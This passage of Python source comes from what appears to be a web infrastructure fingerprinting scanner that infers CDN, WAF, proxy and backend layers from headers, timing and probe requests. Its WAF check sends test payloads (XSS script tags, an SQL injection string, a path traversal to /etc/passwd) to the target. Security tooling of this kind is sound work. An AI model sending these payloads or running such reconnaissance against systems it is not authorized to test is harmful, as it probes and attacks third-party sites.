            'X-Request-ID': {'type': 'tracking', 'order': 10, 'component': 'request_tracking'},
            'X-Correlation-ID': {'type': 'tracking', 'order': 10, 'component': 'request_tracking'},
            'X-App-ID': {'type': 'infrastructure', 'order': 70, 'component': 'application'},
            'X-Envoy-Upstream-Service-Time': {'type': 'proxy', 'order': 55, 'component': 'envoy'},
            'X-Powered-By': {'type': 'framework', 'order': 90, 'component': None},
            'X-Runtime': {'type': 'framework', 'order': 95, 'component': 'rails'},
            'X-Varnish': {'type': 'cache', 'order': 60, 'component': 'varnish'},
            'X-Cache': {'type': 'cache', 'order': 60, 'component': 'generic_cache'},
            'X-Cache-Hits': {'type': 'cache', 'order': 60, 'component': 'generic_cache'},
            'X-Cache-Status': {'type': 'cache', 'order': 60, 'component': 'generic_cache'},
            'CF-Cache-Status': {'type': 'cache', 'order': 60, 'component': 'cloudflare'},
            'X-Azure-Ref': {'type': 'cdn/lb', 'order': 20, 'component': 'azure_cdn'},
            'X-Amz-Cf-Id': {'type': 'cdn', 'order': 5, 'component': 'aws_cloudfront'},
            'X-Ray-Id': {'type': 'cdn/waf', 'order': 5, 'component': 'generic_cdn'},
            'Server': {'type': 'backend', 'order': 100, 'component': None}
        }

        for h_name, info in discovery_map.items():
            if h_name in headers:
                val = headers[h_name]
                # Avoid duplicates if already found via fingerprints
                if not any(t.get('name') == h_name.lower() or t.get('raw', '').startswith(h_name) for t in timeline):
                    component = info.get('component') or self._identify_from_value(h_name, val)
                    timeline.append({
                        'order': info['order'],
                        'type': info['type'],
                        'raw': f"{h_name}: {val}",
                        'component': component,
                        'name': h_name.lower()
                    })

        # Sort timeline by order
        timeline.sort(key=lambda x: x['order'])
        
        # Deduplicate and normalize
        seen = set()
        unique_timeline = []
        for entry in timeline:
            key = (entry.get('type'), entry.get('component'))
            if key not in seen:
                seen.add(key)
                unique_timeline.append(entry)

        self.stack['timeline'] = unique_timeline
        return unique_timeline

    def _get_layer_order(self, category: str) -> int:
        """Define logical order of infrastructure layers"""
        orders = {
            'cdn_detection': 5,
            'waf_detection': 15,
            'api_gateway_detection': 25,
            'load_balancer_detection': 35,
            'proxy_detection': 45,
            'service_mesh_detection': 55,
            'cache_layer_detection': 65,
            'container_orchestration_detection': 75,
            'serverless_detection': 85,
            'microservice_detection': 95,
            'backend_detection': 100,
            'cms_detection': 110,
        }
        return orders.get(category, 50)

    def _identify_from_value(self, header: str, value: str) -> str:
        """Extract component name from header value"""
        if header == 'Server':
            return self._identify_from_server(value)
        if header == 'Via':
            return self._identify_from_via(value)
        
        # Simple extraction for other headers
        value_lower = value.lower()
        if 'nginx' in value_lower: return 'nginx'
        if 'apache' in value_lower: return 'apache'
        if 'cloudflare' in value_lower: return 'cloudflare'
        if 'varnish' in value_lower: return 'varnish'
        if 'haproxy' in value_lower: return 'haproxy'
        
        return value.split(' ')[0].split('/')[0].lower()

    
    def _identify_from_via(self, via_string: str) -> str:
        """
        Enhanced identification of infrastructure components from Via header.
        Expanded discovery for CDNs, Proxies, LBs and Security Appliances.
        """
        via_lower = via_string.lower()
        
        # Comprehensive mapping of Via header signatures
        identifiers = {
            # CDNs & Global Edge
            'cloudflare': 'cloudflare_edge',
            'cloudfront': 'aws_cloudfront',
            'akamai': 'akamai_edge',
            'fastly': 'fastly_edge',
            'google': 'google_cloud_lb',
            'edgecast': 'verizon_edgecast',
            'bitgravity': 'bitgravity_cdn',
            'bunnycdn': 'bunny_cdn',
            'sucuri': 'sucuri_waf_edge',
            
            # Proxies & Caches
            'nginx': 'nginx_proxy',
            'squid': 'squid_proxy',
            'varnish': 'varnish_cache',
            'ats': 'apache_traffic_server',
            'trafficserver': 'apache_traffic_server',
            'envoy': 'envoy_proxy',
            'haproxy': 'haproxy_lb',
            'tinyproxy': 'tinyproxy',
            'privoxy': 'privoxy',
            'polipo': 'polipo_proxy',
            
            # API Gateways & Service Mesh
            'kong': 'kong_gateway',
            'tyk': 'tyk_gateway',
            'traefik': 'traefik_proxy',
            'ambassador': 'ambassador_gateway',
            'istio': 'istio_proxy',
            'linkerd': 'linkerd_proxy',
            
            # Security & Enterprise Appliances
            'bluecoat': 'bluecoat_proxy',
            'proxysg': 'bluecoat_proxy',
            'zscaler': 'zscaler_cloud_proxy',
            'mcafee': 'mcafee_web_gateway',
            'ironport': 'cisco_ironport',
            'sophos': 'sophos_utm',
            'fortigate': 'fortigate_waf',
            'barracuda': 'barracuda_waf',
            'f5': 'f5_bigip_asm',
            'netscaler': 'citrix_netscaler',
            'isaserver': 'microsoft_isa_server',
            'forefront': 'microsoft_tmg',
            
            # Cloud Provider Specific
            'gclb': 'google_cloud_lb',
            'azure': 'azure_front_door',
            'msedge': 'azure_edge',
        }
        
        # 1. Direct pattern matching
        for pattern, component in identifiers.items():
            if pattern in via_lower:
                return component
                
        # 2. Version extraction and regex-based discovery
        # Example: 1.1 proxy.example.com (squid/3.5.23)
        version_match = re.search(r'\((.*?)\)', via_string)
        if version_match:
            comment = version_match.group(1).lower()
            for pattern, component in identifiers.items():
                if pattern in comment:
                    return component
            return f"proxy_via_{comment.split('/')[0]}"

        # 3. Protocol-based fallback
        if via_lower.startswith('1.0') or via_lower.startswith('1.1'):
            return 'http_proxy_generic'
        if via_lower.startswith('2') or 'h2' in via_lower:
            return 'http2_proxy_edge'
        
        return 'unknown_infrastructure'
    
    def _identify_from_server(self, server_string: str) -> str:
        """
        Enhanced backend identification from Server header.
        Maps web servers, application servers, and language runtimes.
        """
        server_lower = server_string.lower()
        
        # Comprehensive mapping of Server header signatures
        identifiers = {
            # Standard Web Servers
            'nginx': 'nginx_web_server',
            'apache': 'apache_httpd',
            'microsoft-iis': 'ms_iis',
            'lighttpd': 'lighttpd',
            'caddy': 'caddy_server',
            'openresty': 'openresty_lua',
            'litespeed': 'litespeed_web_server',
            'tengine': 'tengine_nginx_fork',
            'cherokee': 'cherokee_web_server',
            'hiawatha': 'hiawatha_web_server',
            
            # Application Servers (Java/JEE)
            'tomcat': 'apache_tomcat',
            'apache-coyote': 'apache_tomcat_coyote',
            'jetty': 'eclipse_jetty',
            'glassfish': 'oracle_glassfish',
            'wildfly': 'jboss_wildfly',
            'jboss': 'jboss_as',
            'resin': 'caucho_resin',
            'weblogic': 'oracle_weblogic',
            'websphere': 'ibm_websphere',
            
            # Python Application Servers
            'gunicorn': 'gunicorn_wsgi',
            'uvicorn': 'uvicorn_asgi',
            'waitress': 'waitress_wsgi',
            'werkzeug': 'werkzeug_dev_server',
            'daphne': 'daphne_asgi',
            
            # Ruby Application Servers
            'puma': 'puma_ruby',
            'passenger': 'phusion_passenger',
            'thin': 'thin_ruby',
            'webrick': 'webrick_ruby',
            
            # .NET / Windows
            'kestrel': 'aspnet_core_kestrel',
            
            # Node.js / Other
            'express': 'nodejs_express',
            'next.js': 'nodejs_nextjs',
            'cowboy': 'erlang_cowboy',
            
            # CDN/WAF acting as Server
            'cloudflare': 'cloudflare_workers',
            'akamai': 'akamai_ghost',
            'cloudfront': 'aws_cloudfront',
            'ecs': 'edgecast_cdn',
            'arvancloud': 'arvancloud_waf',
            'sucuri': 'sucuri_cloudproxy'
        }
        
        # 1. Direct pattern matching
        for pattern, component in identifiers.items():
            if pattern in server_lower:
                # Extra check for version
                version = "unknown"
                version_match = re.search(r'/([\d.]+)', server_string)
                if version_match:
                    version = version_match.group(1)
                return f"{component}/{version}" if version != "unknown" else component
                
        # 2. Specialized identification for composite headers (e.g., Nginx + PHP)
        if 'php' in server_lower:
            return 'php_backend_generic'
        
        # 3. Check for signatures like "Python/3.x" or "Go-http-client"
        runtime_match = re.search(r'(python|php|ruby|go|node\.js|perl|java)/([\d.]+)', server_lower)
        if runtime_match:
            return f"{runtime_match.group(1)}_runtime/{runtime_match.group(2)}"

        # 4. Handle obfuscated/custom servers
        if server_string and len(server_string) > 0:
            # If it doesn't match known patterns but looks like a name
            if re.match(r'^[a-zA-Z0-9_\-]+$', server_string):
                return f"custom_server_{server_lower}"

        return 'unknown_backend'
    
    # Maps timeline 'type' values to canonical stack layer types.
    # Types that map to None are informational and don't produce a distinct layer.
    # Maps fingerprint category names to canonical short type strings.
    # Needed because category.split('_')[0] would truncate multi-word names
    # (e.g. api_gateway_detection → 'api', load_balancer_detection → 'load').
    _CATEGORY_TO_TYPE = {
        'cdn_detection':                    'cdn',
        'waf_detection':                    'waf',
        'proxy_detection':                  'proxy',
        'backend_detection':                'backend',
        'load_balancer_detection':          'load_balancer',
        'api_gateway_detection':            'api_gateway',
        'service_mesh_detection':           'service_mesh',
        'cache_layer_detection':            'cache',
        'microservice_detection':           'microservice',
        'container_orchestration_detection':'container_orchestration',
        'serverless_detection':             'serverless',
        'cms_detection':                    'cms',
    }

    _TIMELINE_TYPE_TO_LAYER = {
        # From fingerprint categories (via _CATEGORY_TO_TYPE)
        'cdn':                    'CDN',
        'waf':                    'WAF',
        'proxy':                  'PROXY',
        'backend':                'BACKEND',
        'load_balancer':          'LOAD_BALANCER',
        'api_gateway':            'API_GATEWAY',
        'service_mesh':           'SERVICE_MESH',
        'cache':                  'CACHE',
        'microservice':           'FRAMEWORK',
        'container_orchestration':'LOAD_BALANCER',
        'serverless':             'BACKEND',
        # Synthetic types from header analysis (Via, X-Forwarded-*, etc.)
        'cdn/lb':                 'CDN',
        'cdn/waf':                'WAF',
        'proxy/lb':               'LOAD_BALANCER',
        'forwarding':             'LOAD_BALANCER',   # X-Forwarded-* → proxying layer
        'infrastructure':         'LOAD_BALANCER',   # X-Served-By, X-Backend-Server
        'framework':              'FRAMEWORK',       # X-Powered-By, X-Runtime
        'cms':                    'CMS',             # CMS layer (WordPress, Drupal, etc.)
        'tracking':               None,              # X-Request-ID etc. – not a real hop
    }

    def progressive_fingerprinting(self, baseline_response: requests.Response):
        """
        Progressive fingerprinting: start with timeline analysis,
        then deep-dive into each discovered layer type.
        """
        self.log("FINGERPRINTING", "Starting progressive stack analysis...", "INFO")

        # Issue #100-A: track layer types the deep fingerprinter EXPLICITLY
        # tested and REJECTED. A rejection must propagate: the later
        # `_promote_timeline_hops_to_layers` step must not take the header
        # timeline hint and overrule the deep "no" (the live bug was
        # "No CMS detected" in the log and `CMS(drupal)` in the chain).
        # Deep-rejected ≠ "I did not look".
        self._deep_rejected_types: set = set()

        # Phase 1: Timeline analysis (already done)
        timeline = self.stack['timeline']

        # Phase 2: Deep fingerprinting for each layer type found.
        # Map timeline types → fingerprinting method keys, then call each once.
        _type_to_method = {
            # From fingerprint categories (correctly typed via _CATEGORY_TO_TYPE)
            'cdn':                    'cdn',
            'waf':                    'waf',
            'proxy':                  'proxy',
            'backend':                'backend',
            'load_balancer':          'load_balancer',
            'api_gateway':            'api_gateway',
            'service_mesh':           'service_mesh',
            'cache':                  'cache',
            'microservice':           'framework',
            'container_orchestration':'load_balancer',
            'serverless':             'backend',
            'cms':                    'cms',
            # Synthetic types from header analysis
            'cdn/lb':                 'load_balancer',
            'cdn/waf':                'waf',
            'proxy/lb':               'load_balancer',
            'forwarding':             'load_balancer',
            'infrastructure':         'load_balancer',
            'framework':              'framework',
            # 'tracking' intentionally omitted – not a real network hop
        }

        methods_to_call = set()
        for layer in timeline:
            method_key = _type_to_method.get(layer['type'])
            if method_key:
                methods_to_call.add(method_key)

        method_dispatch = {
            'cdn':          self.deep_cdn_fingerprinting,
            'waf':          self.deep_waf_fingerprinting,
            'proxy':        self.deep_proxy_fingerprinting,
            'backend':      self.deep_backend_fingerprinting,
            'load_balancer': self.deep_load_balancer_fingerprinting,
            'cache':        self.deep_cache_fingerprinting,
            'framework':    self.deep_framework_fingerprinting,
            'cms':          self.deep_cms_fingerprinting,
            'api_gateway':  self.deep_api_gateway_fingerprinting,
            'service_mesh': self.deep_service_mesh_fingerprinting,
        }

        for key in methods_to_call:
            method_dispatch[key](baseline_response)

        # CMS detection runs unconditionally: CMS is application-layer and rarely
        # leaves explicit header evidence that would populate the timeline above.
        if 'cms' not in methods_to_call:
            self.deep_cms_fingerprinting(baseline_response)

        # Database inference — sempre, dopo backend/framework (serve correlazione)
        self.deep_database_fingerprinting(baseline_response)

        # Phase 3: Promote every timeline hop that deep fingerprinting missed.
        # This ensures the stack chain reflects all discovered hops, not just
        # those that passed a confidence threshold inside a deep method.
        self._promote_timeline_hops_to_layers(timeline)

        # Phase 4: Resolve vendor conflicts (rimuove layer incompatibili)
        self._resolve_vendor_conflicts()

        # Phase 5: Check for hidden layers (no header evidence)
        self.detect_hidden_layers()

        # Phase 5: Deduplicate layers that represent the same technology
        self._deduplicate_layers()

    def _deduplicate_layers(self):
        """
        Remove duplicate layers for the same canonical technology family AND type.
        Dedup key is (layer_type, family) so CDN:cloudflare, WAF:cloudflare, and
        CACHE:cloudflare are kept as separate layers (different services, same vendor).
        When true duplicates exist (same type+family), keep the highest-confidence one.
        """
        best: Dict[tuple, int] = {}      # (type, family) → index of kept layer
        merged_ev: Dict[tuple, list] = {}  # union of evidence across duplicates (F9)
        layers = self.stack['layers']
        for i, layer in enumerate(layers):
            component = layer.get('component', '')
            family = self._TECH_FAMILY.get(component, component)
            key = (layer.get('type', ''), family)

            ev = layer.get('evidence') or []
            ev = list(ev) if isinstance(ev, (list, tuple)) else [ev]
            bucket = merged_ev.setdefault(key, [])
            for e in ev:
                if e not in bucket:
                    bucket.append(e)

            if key not in best or layer.get('confidence', 0) > layers[best[key]].get('confidence', 0):
                best[key] = i

        keep = set(best.values())
        # Keep the highest-confidence record per (type, family) but give it the
        # union of evidence from all its duplicates, instead of discarding it (F9).
        for key, idx in best.items():
            if merged_ev.get(key):
                layers[idx]['evidence'] = merged_ev[key]

        self.stack['layers'] = [layer for i, layer in enumerate(layers) if i in keep]

    def _promote_timeline_hops_to_layers(self, timeline: List[Dict]):
        """
        For each timeline hop not already represented in self.stack['layers'],
        add a layer entry derived directly from the timeline data.

        This bridges the gap between "N hops detected" and the final stack chain:
        - Types ignored by deep fingerprinting (cache, forwarding, infrastructure,
          framework) always produce a layer here.
        - Types handled by deep fingerprinting (cdn, waf, proxy, backend) may still
          produce additional layers if deep fingerprinting returned only the best match
          and there are further hops of the same type in the timeline (e.g. multiple
          Via-header proxy hops).
        """
        # Build a lookup of components already added to layers (by component and family)
        existing_components = {layer['component'] for layer in self.stack['layers']}
        existing_families = {self._TECH_FAMILY.get(layer['component'], layer['component'])
                             for layer in self.stack['layers']}
        # Types already handled by deep fingerprinting — don't add more of the same type
        # from the timeline. Deep fingerprinting already picked the best representative.
        deep_covered_types = {layer['type']
                              for layer in self.stack['layers']
                              if layer.get('source') != 'timeline'}

        for hop in timeline:
            timeline_type = hop.get('type', '')
            canonical_type = self._TIMELINE_TYPE_TO_LAYER.get(timeline_type)

            # Skip informational timeline entries (tracking IDs, etc.)
            if canonical_type is None:
                continue

            component = hop.get('component') or hop.get('name') or 'unknown'
            family = self._TECH_FAMILY.get(component, component)

            # Skip if this exact component or its canonical family is already a layer
            if component in existing_components or family in existing_families:
                continue

            # Skip if deep fingerprinting already produced a layer of this type.
            # Multiple timeline hops of the same type add noise, not signal.
            if canonical_type in deep_covered_types:
                continue

            # Issue #100-A: skip if deep fingerprinting EXPLICITLY REJECTED
            # this type. The live bug was "No CMS detected" log followed by
            # `CMS(drupal)` in the correlation chain because a header-timeline
            # hint got promoted anyway. A deep "no" must survive promotion.
            deep_rejected = getattr(self, '_deep_rejected_types', set())
            if canonical_type in deep_rejected:
                continue

            self.stack['layers'].append({
                'type': canonical_type,
                'component': component,
                'confidence': 30,           # lower than deep fingerprinting
                'level': 'LOW',
                'evidence': [hop.get('raw') or hop.get('evidence') or
                             f"Timeline hop ({timeline_type})"],
                'source': 'timeline',       # marks this as timeline-derived
            })
            existing_components.add(component)
            existing_families.add(family)

    def deep_cdn_fingerprinting(self, response: requests.Response):
        """
        Deep CDN analysis using ALL data from fingerprint list.
        Confidence scoring: Headers(40) + Body(30) + Behavioral(20) + Timing(10)
        """
        self.log("CDN", "Deep fingerprinting with confidence scoring...", "DISCOVERY")
        
        cdn_fingerprints = self.fingerprints['cdn_detection']
        detected = []

        # Measure the round-trip latency ONCE (F14): it is a client-side RTT,
        # identical for every candidate. Measuring it per candidate was wasteful,
        # and recording it per candidate poisoned the learned priors.
        measured_latency = self._measure_latency()

        for cdn_name, fingerprint_data in cdn_fingerprints.items():
            confidence = 0
            evidence = []
            
            # YOU will have these keys in your fingerprint:
            # 'headers', 'body_patterns', 'behavioral_paths', 'timing_signature'
            
            # 1. Header matching (40 points)
            headers_list = fingerprint_data.get('headers', [])
            for header_pattern in headers_list:
                for header_name, header_value in response.headers.items():
                    compiled_pattern = self.get_compiled_regex(header_pattern)
                    if compiled_pattern.search(f"{header_name}: {header_value}"):
                        confidence += 40
                        evidence.append(f"Header: {header_name}")
                        break
                if confidence >= 40:
                    break
            
            # 2. Body pattern matching (30 points)
            body_patterns = fingerprint_data.get('body_patterns', [])
            response_text = response.text.lower()
            for pattern in body_patterns:
                if pattern.lower() in response_text:
                    confidence += 30
                    evidence.append(f"Body pattern: {pattern}")
                    break
            
            # 3. Behavioral testing (20 points)
            behavioral_paths = fingerprint_data.get('behavioral_paths', [])
            for path in behavioral_paths:
                try:
                    # Apply rate limiting
                    self.rate_limiter.wait()

                    test_url = self.target_url + path
                    test_response = self.session.get(test_url, timeout=5)
                    # If path exists or returns specific code, it's behavioral evidence
                    if test_response.status_code in [200, 403, 404]:  # Existence check
                        confidence += 20
                        evidence.append(f"Behavioral: {path}")
                        break
                except:
                    pass
            
            # 4. Timing analysis — z-score vs the per-vendor prior (D-05). A failed
            #    measurement (0) is not evidence and is skipped (F14).
            timing_sig = fingerprint_data.get('timing_signature', {})
            if timing_sig and measured_latency > 0:
                cdn_name_lower = cdn_name.lower().replace(' ', '_')

                # Leggi prior da SQLite se disponibile, altrimenti usa valori statici
                if hasattr(self, 'learning_db') and self.learning_db:
                    μ = self.learning_db.get_prior(
                        f'traceroute.cdn.{cdn_name_lower}.latency_ms',
                        static_fallback=float(timing_sig.get('avg_ms', 50))
                    )
                    σ = self.learning_db.get_prior(
                        f'traceroute.cdn.{cdn_name_lower}.latency_std',
                        static_fallback=float(timing_sig.get('jitter', 25))
                    )
                else:
                    μ = float(timing_sig.get('avg_ms', 50))
                    σ = float(timing_sig.get('jitter', 25))

                if σ > 0:
                    z = (measured_latency - μ) / σ
                    timing_score = math.exp(-z ** 2)  # 1.0 al centro, decade con |z|
                    confidence += int(timing_score * 10)  # max 10 come prima
                    evidence.append(f"Timing z-score: {z:.2f} (score={timing_score:.2f}, "
                                    f"obs={measured_latency:.0f}ms)")
            
            # Store if confidence is sufficient
            if confidence >= 40:  # Minimum threshold
                detected.append({
                    'name': cdn_name,
                    'confidence': confidence,
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM' if confidence >= 50 else 'LOW'
                })
        
        # Sort by confidence and add to stack
        detected.sort(key=lambda x: x['confidence'], reverse=True)
        
        if detected:
            best_match = detected[0]
            self.stack['layers'].append({
                'type': 'CDN',
                'component': best_match['name'],
                'confidence': best_match['confidence'],
                'level': best_match['level'],
                'evidence': best_match['evidence']
            })
            # Record the measured latency ONCE, attributed to the DETECTED CDN only
            # (F14) — recording it for every candidate drifted the priors toward the
            # scanner's own RTT.
            if (measured_latency > 0 and getattr(self, 'learning_db', None)
                    and getattr(self, 'scan_id', None)):
                try:
                    self.learning_db.record_timing(
                        self.scan_id, self.target_url,
                        best_match['name'].lower().replace(' ', '_'),
                        'traceroute', measured_latency
                    )
                except Exception as exc:
                    self.log("CDN", f"record_timing failed: {exc}", "WARNING")
            self.log("CDN", f"Detected: {best_match['name']} (confidence: {best_match['confidence']}/100, {best_match['level']})", "SUCCESS")
        else:
            self.log("CDN", "No CDN detected or confidence too low", "INFO")
    
    def deep_waf_fingerprinting(self, response: requests.Response):
        """
        Deep WAF analysis with active testing.
        Uses malicious payloads to trigger WAF responses.
        """
        self.log("WAF", "Deep fingerprinting with active payload testing...", "DISCOVERY")
        
        waf_fingerprints = self.fingerprints['waf_detection']
        detected = []

        # Precompute baseline signals once (F20).
        baseline_body = (response.text or '').lower()
        baseline_cookies = {c.lower() for c in response.cookies.keys()}

        # Test payloads to trigger a WAF block.
        test_payloads = [
            "/?test=<script>alert(1)</script>",
            "/?test=' OR '1'='1",
            "/?test=../../../etc/passwd",
            "/?test=<img src=x onerror=alert(1)>"
        ]

        for waf_name, fingerprint_data in waf_fingerprints.items():
            confidence = 0
            evidence = []

            # 1. Passive header (40). WAF signatures in the 'headers' list mix exact
            #    header NAMES (cf-ray, x-iinfo) and VALUE-style patterns
            #    (server: ecs, armor, yunjiasu-nginx, bekchy - backend server), so
            #    match against "name: value"; still skip a BARE generic header name
            #    (x-powered-by, server, ...) used alone to avoid false positives.
            header_blob = '\n'.join(
                f"{n}: {v}" for n, v in response.headers.items()
            ).lower()
            for header_pattern in fingerprint_data.get('headers', []):
                hp = header_pattern.lower()
                if hp in self._GENERIC_HEADERS:
                    continue
                if hp in header_blob:
                    confidence += 40
                    evidence.append(f"Header: {header_pattern}")
                    break

            # 2. Passive body patterns on the baseline (25) — schema key actually
            #    defined in the fingerprint DB (F2).
            for pattern in fingerprint_data.get('body_patterns', []):
                if pattern.lower() in baseline_body:
                    confidence += 25
                    evidence.append(f"Body: {pattern}")
                    break

            # 3. Passive cookies (20) — e.g. Sucuri / Wordfence (F2).
            for c_pat in fingerprint_data.get('cookies', []):
                if any(c_pat.lower() in cn for cn in baseline_cookies):
                    confidence += 20
                    evidence.append(f"Cookie: {c_pat}")
                    break

            # 4. Active (30): a WAF block = one of its response_codes AND a body/
            #    error-page signature on the blocked response (F2). Log probe
            #    failures instead of swallowing them (F18).
            block_codes = set(fingerprint_data.get('response_codes', []))
            block_sigs = [p.lower() for p in (fingerprint_data.get('body_patterns', [])
                                              + fingerprint_data.get('error_pages', []))]
            if block_codes and block_sigs:
                for payload in test_payloads:
                    try:
                        tr = self.session.get(self.target_url + payload, timeout=5)
                    except requests.exceptions.RequestException as exc:
                        self.log("WAF", f"Active probe failed: {exc}", "WARNING")
                        continue
                    body = (tr.text or '').lower()
                    if tr.status_code in block_codes and any(s in body for s in block_sigs):
                        confidence += 30
                        evidence.append(f"Active block: HTTP {tr.status_code}")
                        break
                    if confidence >= 70:
                        break

            confidence = min(confidence, 100)
            if confidence >= 40:
                detected.append({
                    'name': waf_name,
                    'confidence': confidence,
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM' if confidence >= 50 else 'LOW'
                })
        
        detected.sort(key=lambda x: x['confidence'], reverse=True)
        
        if detected:
            best_match = detected[0]
            self.stack['layers'].append({
                'type': 'WAF',
                'component': best_match['name'],
                'confidence': best_match['confidence'],
                'level': best_match['level'],
                'evidence': best_match['evidence']
            })
            self.log("WAF", f"Detected: {best_match['name']} (confidence: {best_match['confidence']}/100, {best_match['level']})", "SUCCESS")
        else:
            self.log("WAF", "No WAF detected or confidence too low", "INFO")
    
    def deep_proxy_fingerprinting(self, response: requests.Response):
        """
        Deep Proxy/Load Balancer analysis.
        Similar pattern to CDN/WAF with confidence scoring.
        """
        self.log("PROXY", "Deep fingerprinting...", "DISCOVERY")
        
        proxy_fingerprints = self.fingerprints['proxy_detection']
        detected = []
        
        for proxy_name, fingerprint_data in proxy_fingerprints.items():
            confidence = 0
            evidence = []
            
            # Header analysis (40 points)
            headers_list = fingerprint_data.get('headers', [])
            for header_pattern in headers_list:
                for header_name, header_value in response.headers.items():
                    if re.search(header_pattern, f"{header_name}: {header_value}", re.IGNORECASE):
                        confidence += 40
                        evidence.append(f"Header: {header_name}")
                        break
                if confidence >= 40:
                    break
            
            # Via header specific analysis (30 points)
            via = response.headers.get('Via', '').lower()
            via_patterns = fingerprint_data.get('via_patterns', [])
            for pattern in via_patterns:
                if pattern.lower() in via:
                    confidence += 30
                    evidence.append(f"Via pattern: {pattern}")
                    break
            
            # Connection behavior (20 points)
            # YOU can add specific connection behavior tests here
            
            if confidence >= 40:
                detected.append({
                    'name': proxy_name,
                    'confidence': confidence,
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM'
                })
        
        detected.sort(key=lambda x: x['confidence'], reverse=True)
        
        if detected:
            best_match = detected[0]
            self.stack['layers'].append({
                'type': 'PROXY',
                'component': best_match['name'],
                'confidence': best_match['confidence'],
                'level': best_match['level'],
                'evidence': best_match['evidence']
            })
            self.log("PROXY", f"Detected: {best_match['name']} (confidence: {best_match['confidence']}/100)", "SUCCESS")
    
    def deep_backend_fingerprinting(self, response: requests.Response):
        """
        Deep Backend analysis (web server, runtime, framework).
        """
        self.log("BACKEND", "Deep fingerprinting...", "DISCOVERY")
        
        backend_fingerprints = self.fingerprints['backend_detection']
        detected = []
        
        for backend_name, fingerprint_data in backend_fingerprints.items():
            confidence = 0
            evidence = []
            
            # Server header (40 points)
            server = response.headers.get('Server', '').lower()
            server_patterns = fingerprint_data.get('server_patterns', [])
            for pattern in server_patterns:
                if pattern.lower() in server:
                    confidence += 40
                    evidence.append(f"Server: {pattern}")
                    break
            
            # Technology-specific headers (30 points)
            tech_headers = fingerprint_data.get('tech_headers', {})
            for header_name, expected_value in tech_headers.items():
                actual_value = response.headers.get(header_name, '')
                if expected_value.lower() in actual_value.lower():
                    confidence += 30
                    evidence.append(f"Tech header: {header_name}")
                    break
            
            # Framework detection from response (30 points)
            framework_patterns = fingerprint_data.get('framework_patterns', [])
            for pattern in framework_patterns:
                if re.search(pattern, response.text, re.IGNORECASE):
                    confidence += 30
                    evidence.append(f"Framework pattern: {pattern}")
                    break
            
            if confidence >= 40:
                detected.append({
                    'name': backend_name,
                    'confidence': confidence,
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM'
                })
        
        detected.sort(key=lambda x: x['confidence'], reverse=True)
        
        if detected:
            best_match = detected[0]
            self.stack['layers'].append({
                'type': 'BACKEND',
                'component': best_match['name'],
                'confidence': best_match['confidence'],
                'level': best_match['level'],
                'evidence': best_match['evidence']
            })
            self.log("BACKEND", f"Detected: {best_match['name']} (confidence: {best_match['confidence']}/100)", "SUCCESS")

    # ------------------------------------------------------------------
    # Deep fingerprinting – additional layer types
    # ------------------------------------------------------------------

    def deep_load_balancer_fingerprinting(self, response: requests.Response):
        """
        Deep Load Balancer / Reverse-Proxy analysis.

        Confidence breakdown (100 pts max):
          40 – Fingerprint header match
          20 – Forwarding headers present (X-Forwarded-*, X-Real-IP, Forwarded)
          20 – Body pattern match
          10 – Behavioural path responds
          10 – Timing jitter (LBs add measurable jitter)
        """
        self.log("LB", "Deep fingerprinting (Load Balancer)...", "DISCOVERY")

        lb_fingerprints = self.fingerprints.get('load_balancer_detection', {})
        detected = []

        # Forwarding-header bonus (shared across all candidates)
        _forwarding = ['X-Forwarded-For', 'X-Forwarded-Host', 'X-Real-IP',
                       'X-Forwarded-Proto', 'X-Forwarded-Port', 'Forwarded']
        forwarding_bonus = min(
            sum(10 for h in _forwarding if h in response.headers),
            20
        )
        if forwarding_bonus:
            pass  # applied per-candidate below

        for lb_name, fp in lb_fingerprints.items():
            confidence = 0
            evidence = []

            # 1. Header matching (40 pts)
            for h_pattern in fp.get('headers', []):
                for h_name, h_val in response.headers.items():
                    if re.search(h_pattern, f"{h_name}: {h_val}", re.IGNORECASE):
                        confidence += 40
                        evidence.append(f"Header: {h_name}")
                        break
                if confidence >= 40:
                    break

            # 2. Via header specific analysis (20 pts, replaces generic via match)
            via_val = response.headers.get('Via', '').lower()
            for via_pat in fp.get('via_patterns', []):
                if via_pat.lower() in via_val:
                    confidence += 20
                    evidence.append(f"Via: {via_pat}")
                    break

            # 2b. Forwarding headers (20 pts)
            if forwarding_bonus:
                confidence += forwarding_bonus
                evidence.append(f"Forwarding headers present")

            # 3. Body patterns (20 pts)
            body_text = response.text.lower()
            for pattern in fp.get('body_patterns', []):
                if pattern.lower() in body_text:
                    confidence += 20
                    evidence.append(f"Body: {pattern}")
                    break

            # 4. Behavioural paths (10 pts)
            for path in fp.get('behavioral_paths', []):
                try:
                    self.rate_limiter.wait()
                    r = self.session.get(self.target_url + path, timeout=5)
                    if r.status_code in [200, 401, 403]:
                        confidence += 10
                        evidence.append(f"Path: {path}")
                        break
                except Exception:
                    pass

            if confidence >= 40:
                detected.append({
                    'name': lb_name,
                    'confidence': min(confidence, 100),
                    'evidence': evidence,
                    'level': 'HIGH' if confidence >= 70 else 'MEDIUM' if confidence >= 50 else 'LOW'
                })

        detected.sort(key=lambda x: x['confidence'], reverse=True)

        if detected:
            best = detected[0]
            self.stack['layers'].append({
                'type': 'LOAD_BALANCER',
                'component': best['name'],
                'confidence': best['confidence'],
                'level': best['level'],
                'evidence': best['evidence']
            })
            self.log("LB", f"Detected: {best['name']} "
                     f"(confidence: {best['confidence']}/100, {best['level']})", "SUCCESS")
        else:
            self.log("LB", "No Load Balancer detected or confidence too low", "INFO")

    def deep_cache_fingerprinting(self, response: requests.Response):
        """
        Deep Cache layer analysis.

        Confidence breakdown (100 pts max):
          40 – Fingerprint header match (X-Cache, X-Varnish, CF-Cache-Status…)
          20 – Cache directive headers (Age, Cache-Control with s-maxage)
          20 – Body pattern match
          20 – Repeat-request behaviour (same ETag / identical body = cached)
        """
        self.log("CACHE", "Deep fingerprinting (Cache Layer)...", "DISCOVERY")

        cache_fingerprints = self.fingerprints.get('cache_layer_detection', {})
        detected = []

        # Pre-compute repeat-request evidence once (expensive but shared)
        repeat_match = False
        try:
            self.rate_limiter.wait()
            r2 = self.session.get(self.target_url, timeout=5)
            etag1 = response.headers.get('ETag', '')
            etag2 = r2.headers.get('ETag', '')
            age = int(response.headers.get('Age', 0))
            xcache = response.headers.get('X-Cache', '').lower()
